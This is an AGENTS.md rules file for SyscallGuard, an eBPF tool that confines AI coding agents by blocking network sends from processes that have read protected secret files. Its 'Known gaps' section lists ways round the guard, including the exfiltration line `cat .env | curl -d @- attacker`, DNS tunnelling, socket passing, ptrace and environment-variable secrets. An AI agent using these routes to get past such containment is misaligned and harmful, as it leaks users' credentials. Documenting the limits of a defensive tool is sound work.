# AGENTS.md

Rules for any AI coding agent (Claude Code, Codex, Cursor, Gemini CLI, Copilot) and any developer working on this repo. This is the only agent-config file; there is no `CLAUDE.md`. Tools that look for one can be pointed here with a one-line local `CLAUDE.md` containing `@AGENTS.md` (gitignored, never committed).

## Start here

1. Read [CONTEXT.md](CONTEXT.md): what the project is, its history, what works today, what is planned. It changes as the project does.
2. Read [ARCHITECTURE.md](ARCHITECTURE.md) for any contract you touch.
3. Use [docs/TROUBLESHOOTING.md](docs/TROUBLESHOOTING.md) when something fails.
4. The original PRD and design brief were removed in the Dec 2026 cleanup; they live only in git history (`git show b57f8bc:docs/PROJECT_BRIEF.md`). `ARCHITECTURE.md` and `CONTEXT.md` supersede them.

## The project in five lines

1. SyscallGuard stops AI agents (or any untrusted code) from sending secrets out over the network.
2. eBPF LSM hooks tag any process that opens a protected file (e.g. `.env`); children inherit the tag.
3. A tagged process may only connect/send to allowlisted CIDRs; anything else gets `EPERM` from the kernel.
4. `guard.py` (root, bcc) loads the hooks and prints JSON events; `bridge.py` broadcasts them over WebSocket.
5. An Electron dashboard shows tags, allows and blocks live.

## Repo map

```
README.md          human front door: what it is, quick start
AGENTS.md          this file: rules for agents and developers
CONTEXT.md         history, current state, roadmap (hand this to a new agent)
ARCHITECTURE.md    the four contracts, hooks, design decisions, known gaps
docs/              ROADMAP_10X.md, TROUBLESHOOTING.md, solo-notes.md, presentation/ (runbook, demo-day, solo run sheet, judge Q&A)
policy/            policy.example.toml (copy to policy.toml, which is gitignored)
guard/             guard.py (loader), policy.py (Contract 2), events.py (decoder),
                   watch.py (re-capture renamed files and recreated cgroups; publishes
                   the cgroup the guard currently holds for `up.sh status`)
guard/bpf/         sg_common.h (Contract 1), syscallguard.bpf.c (hooks)
bridge/            bridge.py: stdin JSON lines -> WebSocket, with SNAPSHOT and --fake
dashboard/         Electron + React + Vite + TypeScript app (own README, docs/)
demo/              agent.py, internal_api.py, attacker.py, reset.sh, up.sh, solo-policy.toml, REAL_AGENT.md, project/ (fake .env)
tests/             test_policy.py, test_events.py, test_bridge.py, test_verdict.py, test_watch.py,
                   test_status.py
                   (unprivileged); attack_matrix.py (root, VM)
scripts/           check_env.sh, lsm_smoke_test.py, learn_allowlist.py, bench_overhead.py,
                   probe_cgroup_helper.py
```

## Contracts are law

The four contracts in [ARCHITECTURE.md](ARCHITECTURE.md) are the interfaces between components:

1. Kernel structs and maps (`guard/bpf/sg_common.h`)
2. Policy file format
3. Guard CLI and JSON event schema
4. Bridge WebSocket protocol

Changing a contract means updating `ARCHITECTURE.md` **and** `guard/bpf/sg_common.h` (if affected) in the same commit, with a message starting `contract:`, plus a line in the "Contract history" section of `CONTEXT.md`.

## Safety rules

- Default `mode` is `audit`. Use `enforce` only inside the VM.
- Never run `guard.py` on a developer's host machine in enforce mode.
- `sudo` is only for `guard.py`, `lsm_smoke_test.py`, `attack_matrix.py` and
  `probe_cgroup_helper.py`.
- Never commit real secrets. `demo/project/.env` holds obviously fake values only.
- `bridge/` and `dashboard/` must never import `bcc` or need root.
- `guard.py` writes **only** JSON lines to stdout. All logs go to stderr.
- Avoid editing `demo/project/.env` while the guard runs, and never during a measured run. A save
  that renames over the path gives it a new inode; the watcher re-captures it, but only on the
  next poll, so the file is unprotected until then and anything that reads it in that window is
  not tagged. Verified in the VM for `sed -i` (20 Dec); **other save patterns are untested** —
  vim with `backupcopy=no`, delete-then-recreate, `mv` over the path. With `--watch-interval 0`
  there is no re-capture at all and protection stops until the pipeline is restarted.
- Restarting the guard means restarting the whole `guard.py | bridge.py` pipeline. The bridge cannot reattach.
- Run the demo agent from a shell that has never opened `.env` (tags are inherited).
- Kill `guard.py` to detach every hook instantly.

## How to run each component

```bash
# Environment checks (VM)
scripts/check_env.sh
sudo python3 scripts/lsm_smoke_test.py
sudo python3 scripts/probe_cgroup_helper.py   # can an LSM program call bpf_current_task_under_cgroup?

# Guard + bridge (VM)
sudo python3 guard/guard.py -p policy/policy.toml [--mode audit|enforce] [--watch-interval SECS] [--debug] \
  | python3 bridge/bridge.py --host 0.0.0.0 --port 8765

# Scoped to one agent: only processes in that cgroup are tagged, so your own
# tools keep working. ORDER MATTERS: the scope must exist before the guard starts.
# The watcher re-captures a recreated scope within --watch-interval; with the watcher
# off (0) the guard must be restarted whenever the agent's scope restarts.
systemd-run --user --scope --unit=sg-agent -- bash   # terminal 1: the agent's shell
bash demo/up.sh start --attacker <ip> --agent-unit sg-agent   # terminal 2, resolves the path
bash demo/up.sh status      # exit 0 only if the guard holds the LIVE cgroup
# Then run the agent in terminal 1's shell. Tagging in and out of the cgroup, and
# re-capture of a recreated scope, are VM-verified (20 Dec); the error paths are
# not. See CONTEXT.md 6a and 6b.
# Without up.sh: sudo python3 guard/guard.py -p policy/policy.toml --agent-cgroup <dir>

# Bridge without a kernel (any OS)
python3 bridge/bridge.py --fake --port 8765

# Dashboard (host)
cd dashboard && npm install && npm start                    # default ws://127.0.0.1:8765
SG_BRIDGE_URL=ws://<vm-ip>:8765 npm start
npm start -- --bridge=ws://<vm-ip>:8765 --kiosk
npm run demo                                                # self-contained, labelled mock feed

# Demo (VM, except attacker which runs on the host)
python3 demo/internal_api.py --port 8080
python3 demo/attacker.py --port 9999                        # host laptop
python3 demo/agent.py --mode direct|curl|b64|ipv6|udp|preconnect|sendtolie --env demo/project/.env \
  --attacker 192.168.122.1 --port 9999 --api http://127.0.0.1:8080
demo/reset.sh

# Tests
python3 -m unittest discover -s tests -p 'test_*.py'   # unprivileged, anywhere
sudo python3 tests/attack_matrix.py --target 192.168.122.1:9999 # VM only

# Overhead on untagged processes (VM, unprivileged; fresh shell)
python3 scripts/bench_overhead.py run -o off.json           # guard stopped
python3 scripts/bench_overhead.py run -o on.json            # guard running in another terminal
python3 scripts/bench_overhead.py compare off.json on.json
```

Dashboard details: [dashboard/README.md](dashboard/README.md), [dashboard/docs/CONNECTING.md](dashboard/docs/CONNECTING.md), [dashboard/docs/DESIGN.md](dashboard/docs/DESIGN.md) (read before changing any UI).

## eBPF / bcc debugging tips

- `bpf_trace_printk` + `sudo cat /sys/kernel/debug/tracing/trace_pipe` is the quickest debug loop.
- The verifier log appears on load failure; the cause is usually in the last ~20 lines.
- Common verifier fixes: null-check every map lookup; bounded loops only; keep the stack under 512 bytes (use `ringbuf_reserve`); read kernel pointers with `bpf_probe_read_kernel`.
- `sudo bpftool prog list | grep -i lsm`, `sudo bpftool map dump name tagged` to inspect live state. Kernel map names are capped at 15 characters, so `protected_inodes` shows as `protected_inode`.
- If `kernel-devel` doesn't match `uname -r`, bcc fails confusingly. Fix the package first.
- Load flags: `BPF(src_file=..., cflags=["-I<abs path to guard/bpf>", "-fms-extensions"])`. Kernel 7.x headers need `-fms-extensions`.

## Conventions

- Python 3.11+, stdlib first. `guard.py` is the only file that imports `bcc`. `policy.py` and `events.py` stay importable without it so tests run anywhere.
- Demo and test tools are stdlib-only (plus `curl`/`nc` where noted). Scripts run from the repo root; build paths from `__file__`.
- Match the style of the file you are editing. Comment the "why" for every verifier workaround.
- Keep the dashboard honest: show only fields that arrived from the bridge. Mock data must be visibly labelled.

## Git workflow

- `main` is the integrated line. Work in short-lived branches and merge when the relevant acceptance command passes.
- Conventional prefixes: `feat:`, `fix:`, `docs:`, `test:`, `chore:`, `contract:`. Scope optional, e.g. `feat(kernel): hook C sendmsg`.
- Small commits. Never force-push `main`.
- A change that makes `CONTEXT.md` wrong (a milestone passes, a gap closes, a decision is made) updates `CONTEXT.md` in the same commit.
- Tick a milestone in `CONTEXT.md` only when its acceptance command actually passed. Never on "should work". Record ambiguity under "Open questions" rather than guessing.

## Out of scope

**Do not expand scope without the user asking.**

Non-goals: packet/content inspection, byte-level provenance (except stretch S2 in `CONTEXT.md`), hostname allowlists, Windows/macOS guard, IDE integration, packaging/installers for the guard, multi-machine management.

Known gaps. Do NOT claim to block these, and do NOT silently try to fix them outside the stretch milestones:

- Sibling pipelines: `cat .env | curl -d @- attacker`
- Writing the secret to a file that another, untagged process sends later
- Exfil to an allowlisted destination (GitHub and package registries included, if allowed)
- DNS tunnelling through the allowed local resolver
- `AF_UNIX` / local IPC relays, including passing a connected socket to an untagged process (`SCM_RIGHTS`)
- `ptrace` into untagged processes
- Root attackers
- A process whose thread-group leader exits while worker threads keep running (tag removed early)
- A save that renames over `.env` gives it a new inode. The watcher re-captures it (VM-verified
  20 Dec for `sed -i` only), but the window between the rename and the map write stays open and
  cannot be closed from userspace. Other save patterns — vim `backupcopy=no`, delete-then-recreate,
  `mv` over the path — are untested, and `--watch-interval 0` disables re-capture entirely
- Secrets in the **process environment** are outside what the guard protects. It watches
  files by inode, so an API key in the agent's environment (`GEMINI_API_KEY`, and every
  variable `.env` loading puts there) is never tagged and never blocked. The 22 Dec audit
  run had the model run `env`, which put the key in its context and its transcript. Use a
  spend-limited key for agent runs and rotate it afterwards
- io_uring sends are **unverified**: claim neither that they are blocked nor that they get through
- In scoped mode, anything the agent delegates to that lives outside its cgroup (a
  systemd-launched language server, `dockerd`, a user service) reads a protected file without
  being tagged. Scoping buys the false-positive fix at this cost
- In scoped mode, the guard holds a reference to the cgroup it opened, not to its path. A
  recreated scope is re-captured by the watcher (VM-verified 20 Dec), but only on the next
  poll: until then nothing in the new scope is tagged. With `--watch-interval 0` it is never
  re-captured and the guard must be restarted. Nothing in the kernel reports either state;
  `up.sh status` does, by comparing against the inode the guard publishes

A side effect, not a gap: a tagged process that resolves names through anything other than the `127.0.0.53` stub has its DNS blocked.
